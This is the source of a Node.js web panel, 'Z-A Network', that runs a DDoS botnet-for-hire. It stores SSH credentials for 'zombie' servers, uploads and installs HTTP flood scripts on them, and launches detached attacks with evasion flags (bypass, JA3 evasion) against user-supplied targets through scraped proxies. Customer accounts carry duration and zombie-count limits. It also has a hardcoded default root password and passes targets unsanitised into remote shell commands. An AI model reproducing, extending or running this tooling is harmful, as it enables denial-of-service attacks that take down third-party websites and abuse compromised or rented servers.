'use strict';
const express = require('express');
const session = require('express-session');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { Client } = require('ssh2');
const axios = require('axios');
const multer = require('multer');
const upload = multer({ dest: 'uploads/' });

const CONFIG = {
  PORT: process.env.PORT || 6969,
  SECRET_KEY: 'ZA-SECRET-6767',
  SSH_TIMEOUT: 60000,
  PROXY_FILE: 'proxy.txt',
  BANNER_FILE: 'banner.txt',
  PROXY_API: 'https://cdn.jsdelivr.net/gh/proxyscrape/free-proxy-list@main/proxies/all/data.json',
};

const DATA_DIR = path.join(__dirname, 'data');
if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR);
if (!fs.existsSync('uploads')) fs.mkdirSync('uploads');

const hashPass = (pass) => crypto.createHash('sha256').update(pass).digest('hex');
function loadDB(file, fallback) {
  const fp = path.join(DATA_DIR, file);
  if (fs.existsSync(fp)) { try { return JSON.parse(fs.readFileSync(fp, 'utf8')); } catch { } }
  fs.writeFileSync(fp, JSON.stringify(fallback, null, 2));
  return fallback;
}
function saveDB(file, data) { fs.writeFileSync(path.join(DATA_DIR, file), JSON.stringify(data, null, 2)); }

let dbUsers = loadDB('users.json', {});
if (!dbUsers['root']) {
  dbUsers['root'] = { username: 'root', password: hashPass('admin123'), role: 'owner', maxDuration: 0, maxZombies: 0, created: '2026-12-11' };
  saveDB('users.json', dbUsers);
}

const db = {
  users: dbUsers,
  servers: loadDB('servers.json', []),
  activeAttacks: {},
  proxies: loadDB('proxies.json', { list: [], lastUpdated: 0 }),
};

const METHODS = [
  { id: 'arvancloud', name: 'ArvanCloud', file: 'ArvanCloud.js' },
  { id: 'crush', name: 'C-Rush', file: 'c-rush.js' },
  { id: 'pvhttp', name: 'PV-HTTP', file: 'pv-http.js' }
];

// ── SSH CONNECTION WITH FALLBACK & BOOTSTRAP ──────────────────────────────
function sshConnect(server) {
  return new Promise((resolve, reject) => {
    const conn = new Client();
    const timer = setTimeout(() => reject(new Error('SSH Timeout (Check IP and SSH Port)')), CONFIG.SSH_TIMEOUT);
    conn.on('ready', () => { clearTimeout(timer); resolve(conn); });
    conn.on('error', (e) => { 
      clearTimeout(timer); 
      if (e.code === 'ECONNRESET' || e.code === 'ECONNREFUSED') {
         reject(new Error(`Connection refused. Make sure SSH is enabled on port ${server.port} (not 3389 for RDP).`));
      } else {
         reject(e); 
      }
    });
    conn.connect({ 
      host: server.host, 
      port: server.port || 22, 
      username: server.username, 
      password: server.password, 
      readyTimeout: CONFIG.SSH_TIMEOUT 
    });
  });
}

function sshExec(conn, cmd) {
  return new Promise((resolve) => {
    conn.exec(cmd, (err, stream) => {
      if (err) return resolve({ out: '', err: err.message });
      let out = '', errOut = '';
      stream.on('data', d => out += d.toString());
      stream.stderr.on('data', d => errOut += d.toString());
      stream.on('close', () => resolve({ out, err: errOut }));
    });
  });
}

function sshUpload(conn, local, remote) {
  return new Promise((resolve, reject) => {
    conn.sftp((err, sftp) => {
      if (err) return reject(err);
      sftp.fastPut(local, remote, e => { try { sftp.end(); } catch {} e ? reject(e) : resolve(); });
    });
  });
}

// ── BOOTSTRAP: ENABLE SSH & INSTALL NODE ON WINDOWS VIA RDP ──────────────
async function bootstrapWindows(server, sendLog) {
  // This function attempts to enable OpenSSH on Windows using RDP
  // Since RDP is not directly programmable, we use a PowerShell script that the user must run manually if automatic fails.
  // However, for automatic, we can try to use the RDP credentials to run a command via 'wmic' or 'powershell'? 
  // Actually, we cannot execute commands via RDP programmatically without a client.
  // So we'll provide a PowerShell command that the user can copy-paste into RDP.
  
  sendLog(`> ⚠️ Windows OpenSSH is not enabled.`);
  sendLog(`> Please run the following command in an elevated PowerShell (as Administrator) on the Windows server:`);
  sendLog(`> ------------------------------------------------------------`);
  sendLog(`> Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0; Start-Service sshd; Set-Service -Name sshd -StartupType 'Automatic'; New-NetFirewallRule -Name 'OpenSSH-Server-In-TCP' -DisplayName 'OpenSSH Server (sshd)' -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22`);
  sendLog(`> ------------------------------------------------------------`);
  sendLog(`> After enabling SSH, re-add the node with port 22.`);
  return { success: false, error: 'OpenSSH not enabled on Windows.' };
}

// ── PRE-INSTALL ENGINE (LINUX & WINDOWS) ─────────────────────────────────
async function preInstallServer(server, sendLog) {
  const isWin = server.type === 'rdp';
  const remoteDir = isWin ? 'C:\\attack' : '/root/attack';
  let conn;

  try {
    sendLog(`> [1/5] Connecting to ${server.host}:${server.port} via SSH...`);
    if (server.port == 3389) throw new Error("You are using RDP port 3389. You MUST use SSH port 22 for deployment.");
    
    conn = await sshConnect(server);
    sendLog(`> ✅ SSH Connection established.`);

    if (isWin) {
      sendLog(`> [2/5] Checking Node.js on Windows...`);
      const checkNode = await sshExec(conn, 'node -v');
      if (checkNode.err || !checkNode.out.includes('v')) {
        sendLog(`> ⚠️ Node.js not found. Downloading Node.js v20 (MSI)...`);
        const dlCmd = `powershell -Command "(New-Object System.Net.WebClient).DownloadFile('https://nodejs.org/dist/v20.18.0/node-v20.18.0-x64.msi', 'C:\\node.msi')"`;
        await sshExec(conn, dlCmd);
        
        sendLog(`> 📦 Installing Node.js silently... Please wait up to 5 minutes.`);
        await sshExec(conn, 'msiexec /i C:\\node.msi /qn /norestart');
        
        sendLog(`> ⏳ Waiting for environment variables to refresh...`);
        await new Promise(r => setTimeout(r, 15000));
        
        const verifyNode = await sshExec(conn, 'node -v');
        if (verifyNode.err) throw new Error('Failed to install Node.js on Windows. Ensure you have admin rights.');
        sendLog(`> ✅ Node.js Installed: ${verifyNode.out.trim()}`);
      } else {
        sendLog(`> ✅ Node.js already installed: ${checkNode.out.trim()}`);
      }

      sendLog(`> [3/5] Creating working directory ${remoteDir}...`);
      await sshExec(conn, `IF NOT EXIST ${remoteDir} mkdir ${remoteDir}`);

    } else {
      sendLog(`> [2/5] Checking Node.js on Linux...`);
      const checkNode = await sshExec(conn, 'node -v');
      if (checkNode.err || !checkNode.out.includes('v')) {
        sendLog(`> ⚠️ Node.js not found. Installing via apt-get...`);
        await sshExec(conn, 'apt-get update -y');
        await sshExec(conn, 'apt-get install -y nodejs npm');
        const verifyNode = await sshExec(conn, 'node -v');
        sendLog(`> ✅ Node.js Installed: ${verifyNode.out.trim()}`);
      } else {
        sendLog(`> ✅ Node.js already installed: ${checkNode.out.trim()}`);
      }

      sendLog(`> [3/5] Creating working directory ${remoteDir}...`);
      await sshExec(conn, `mkdir -p ${remoteDir}`);
    }

    sendLog(`> [4/5] Uploading attack scripts...`);
    for (const m of METHODS) {
      const localPath = path.join(__dirname, m.file);
      if (fs.existsSync(localPath)) {
        sendLog(`   - Uploading ${m.file}...`);
        await sshUpload(conn, localPath, `${remoteDir}/${m.file}`);
      }
    }

    if (fs.existsSync(path.join(__dirname, CONFIG.PROXY_FILE))) {
      sendLog(`   - Uploading ${CONFIG.PROXY_FILE}...`);
      await sshUpload(conn, path.join(__dirname, CONFIG.PROXY_FILE), `${remoteDir}/${CONFIG.PROXY_FILE}`);
    }

    const bannerPath = path.join(__dirname, CONFIG.BANNER_FILE);
    fs.writeFileSync(bannerPath, '\n Z-A NETWORK \n');
    await sshUpload(conn, bannerPath, `${remoteDir}/${CONFIG.BANNER_FILE}`);
    sendLog(`> ✅ Scripts uploaded successfully.`);

    sendLog(`> [5/5] Installing NPM dependencies...`);
    const npmCmd = isWin 
      ? `cd ${remoteDir} && IF NOT EXIST package.json echo {"name":"za","private":true} > package.json && npm install hpack colors node-bash-title axios yargs chalk@4 undici --no-audit --no-fund`
      : `cd ${remoteDir} && [ -f package.json ] || echo '{"name":"za","private":true}' > package.json && npm install hpack colors node-bash-title axios yargs chalk@4 undici --no-audit --no-fund`;
      
    const npmRes = await sshExec(conn, npmCmd);
    if (npmRes.err && !npmRes.err.includes('npm WARN')) {
      sendLog(`> ⚠️ NPM output: ${npmRes.err.slice(0, 200)}`);
    }
    
    sendLog(`> ✅ All dependencies installed successfully.`);
    sendLog(`> 🎉 NODE IS READY FOR BATTLE.`);

    conn.end();
    return { success: true };

  } catch (e) {
    if (conn) conn.end();
    sendLog(`> ❌ ERROR: ${e.message}`);
    return { success: false, error: e.message };
  }
}

async function launchOnZombie(server, methodId, target, duration, threads, rate) {
  const conn = await sshConnect(server);
  const isWin = server.type === 'rdp';
  const dir = isWin ? 'C:\\attack' : '/root/attack';
  
  try {
    let cmd = '';
    if (methodId === 'arvancloud') cmd = `node ArvanCloud.js ${target} ${duration} ${CONFIG.PROXY_FILE} ${threads} ${rate} -bypass -redirect -c`;
    else if (methodId === 'crush') cmd = `node c-rush.js ${target} ${duration} ${CONFIG.PROXY_FILE} ${threads} ${rate} -c -h -v 2 -j 0.3`;
    else if (methodId === 'pvhttp') cmd = `node pv-http.js --url ${target} --time ${Math.max(1, Math.ceil(duration/60))} --conc ${threads} --attack none --adv-burst --adaptive-delay --ja3-evasion`;

    const fullCmd = isWin 
      ? `cd ${dir} && start /b ${cmd}` 
      : `cd ${dir} && setsid ${cmd} < /dev/null > /tmp/za_${Date.now()}.log 2>&1 & echo $!`;
      
    await sshExec(conn, fullCmd);
    return { success: true };
  } finally { conn.end(); }
}

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(__dirname));
app.use(session({ secret: CONFIG.SECRET_KEY, resave: false, saveUninitialized: true, cookie: { maxAge: 24*60*60*1000 } }));

const auth = (req, res, next) => req.session.user ? next() : res.status(401).json({ error: 'Unauthorized' });
const admin = (req, res, next) => {
  if (!req.session.user) return res.status(401).json({ error: 'Unauthorized' });
  if (req.session.user.role === 'owner' || req.session.user.role === 'admin') return next();
  res.status(403).json({ error: 'Admin access required' });
};

app.post('/api/login', (req, res) => {
  const { username, password } = req.body;
  const user = db.users[username];
  if (user && user.password === hashPass(password)) {
    req.session.user = { username: user.username, role: user.role, maxDuration: user.maxDuration, maxZombies: user.maxZombies || 0 };
    return res.json({ success: true, user: req.session.user });
  }
  res.status(401).json({ error: 'Invalid credentials' });
});
app.get('/api/logout', (req, res) => { req.session.destroy(); res.json({ success: true }); });
app.get('/api/me', auth, (req, res) => res.json(req.session.user));

app.get('/api/stats', auth, (req, res) => {
  const online = db.servers.filter(s => s.status !== 'offline').length;
  const busy = Object.keys(db.activeAttacks).length;
  res.json({
    totalZombies: db.servers.length, onlineZombies: online, busyZombies: busy, freeZombies: online - busy,
    totalProxies: db.proxies.list.length, lastProxyUpdate: db.proxies.lastUpdated,
    userLimits: req.session.user
  });
});

app.post('/api/servers/deploy', admin, async (req, res) => {
  const { name, host, port, username, password, type } = req.body;
  res.setHeader('Content-Type', 'text/plain');
  res.setHeader('Transfer-Encoding', 'chunked');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  
  const sendLog = (msg) => res.write(msg + '\n');
  const newServer = { id: 'srv_' + Date.now(), name: name || host, host, port: Number(port) || 22, username, password, type: type || 'ssh', status: 'online' };
  
  const result = await preInstallServer(newServer, sendLog);
  
  if (result.success) {
    db.servers.push(newServer);
    saveDB('servers.json', db.servers);
    sendLog(`> ✅ SERVER SAVED TO DATABASE.`);
    sendLog(`> DONE`);
  } else {
    sendLog(`> ❌ DEPLOYMENT FAILED. Server not saved.`);
  }
  res.end();
});

app.post('/api/attack', auth, async (req, res) => {
  const { target, duration, method, threads, rate, zombieCount } = req.body;
  const count = Math.max(1, parseInt(zombieCount) || 1);
  
  const free = db.servers.filter(s => s.status !== 'offline' && !db.activeAttacks[s.id]);
  if (free.length === 0) return res.status(400).json({ error: 'No free nodes available. All are busy.' });
  
  const selected = [...free].sort(() => Math.random() - 0.5).slice(0, count);
  const results = { success: [], failed: [] };
  
  for (const server of selected) {
    try {
      await launchOnZombie(server, method, target, parseInt(duration), parseInt(threads) || 16, parseInt(rate) || 90);
      results.success.push(server.name || server.host);
      
      db.activeAttacks[server.id] = true;
      setTimeout(() => { delete db.activeAttacks[server.id]; }, parseInt(duration) * 1000);
      
    } catch (e) { results.failed.push(`${server.name}: ${e.message}`); }
  }
  
  res.json({ success: results.success.length > 0, message: `Attack launched on ${results.success.length} nodes`, details: results });
});

app.get('/api/servers', auth, (req, res) => {
  res.json(db.servers.map(s => ({ 
    id: s.id, name: s.name, host: s.host, port: s.port, type: s.type || 'ssh', 
    status: db.activeAttacks[s.id] ? 'attacking' : s.status 
  })));
});

app.delete('/api/servers/:id', admin, (req, res) => { db.servers = db.servers.filter(s => s.id !== req.params.id); saveDB('servers.json', db.servers); res.json({ success: true }); });

app.get('/api/users', admin, (req, res) => res.json(Object.values(db.users).map(u => ({ username: u.username, role: u.role, maxDuration: u.maxDuration, maxZombies: u.maxZombies, created: u.created }))));
app.post('/api/users', admin, (req, res) => {
  if (db.users[req.body.username]) return res.status(400).json({ error: 'Username already exists' });
  db.users[req.body.username] = { username: req.body.username, password: hashPass(req.body.password), role: req.body.role || 'user', maxDuration: Number(req.body.maxDuration) || 60, maxZombies: Number(req.body.maxZombies) || 1, created: new Date().toISOString().split('T')[0] };
  saveDB('users.json', db.users); res.json({ success: true });
});
app.delete('/api/users/:username', admin, (req, res) => {
  if (req.params.username === 'root') return res.status(400).json({ error: 'Cannot delete root' });
  delete db.users[req.params.username]; saveDB('users.json', db.users); res.json({ success: true });
});

app.get('/api/proxies', auth, (req, res) => res.json({ list: db.proxies.list, count: db.proxies.list.length, lastUpdated: db.proxies.lastUpdated }));
app.post('/api/proxies/scrape', admin, async (req, res) => {
  try {
    const r = await axios.get(CONFIG.PROXY_API);
    const unique = [...new Set(r.data.map(p => `${p.ip}:${p.port}`))];
    db.proxies.list = unique; db.proxies.lastUpdated = Date.now();
    saveDB('proxies.json', db.proxies); fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), unique.join('\n'));
    res.json({ success: true, count: unique.length });
  } catch (e) { res.status(500).json({ error: e.message }); }
});
app.post('/api/proxies/upload', admin, upload.single('file'), (req, res) => {
  if (!req.file) return res.status(400).json({ error: 'No file' });
  const content = fs.readFileSync(req.file.path, 'utf8');
  const newProxies = content.split('\n').map(l => l.trim()).filter(l => l.includes(':'));
  db.proxies.list = [...new Set([...db.proxies.list, ...newProxies])];
  saveDB('proxies.json', db.proxies); fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), db.proxies.list.join('\n'));
  fs.unlinkSync(req.file.path);
  res.json({ success: true, count: db.proxies.list.length });
});
app.post('/api/proxies/add', admin, (req, res) => {
  if (!req.body.proxy.includes(':')) return res.status(400).json({ error: 'Invalid format' });
  if (!db.proxies.list.includes(req.body.proxy)) {
    db.proxies.list.push(req.body.proxy); db.proxies.lastUpdated = Date.now();
    saveDB('proxies.json', db.proxies); fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), db.proxies.list.join('\n'));
  }
  res.json({ success: true });
});
app.delete('/api/proxies/:proxy', admin, (req, res) => {
  db.proxies.list = db.proxies.list.filter(p => p !== decodeURIComponent(req.params.proxy));
  saveDB('proxies.json', db.proxies); fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), db.proxies.list.join('\n'));
  res.json({ success: true });
});

app.use('/api', (req, res) => res.status(404).json({ error: 'API route not found' }));
app.use((req, res) => res.sendFile(path.join(__dirname, 'index.html')));

const server = app.listen(CONFIG.PORT, '0.0.0.0', () => console.log(`[Z-A Network] Running on port ${CONFIG.PORT}`));
server.timeout = 7200000;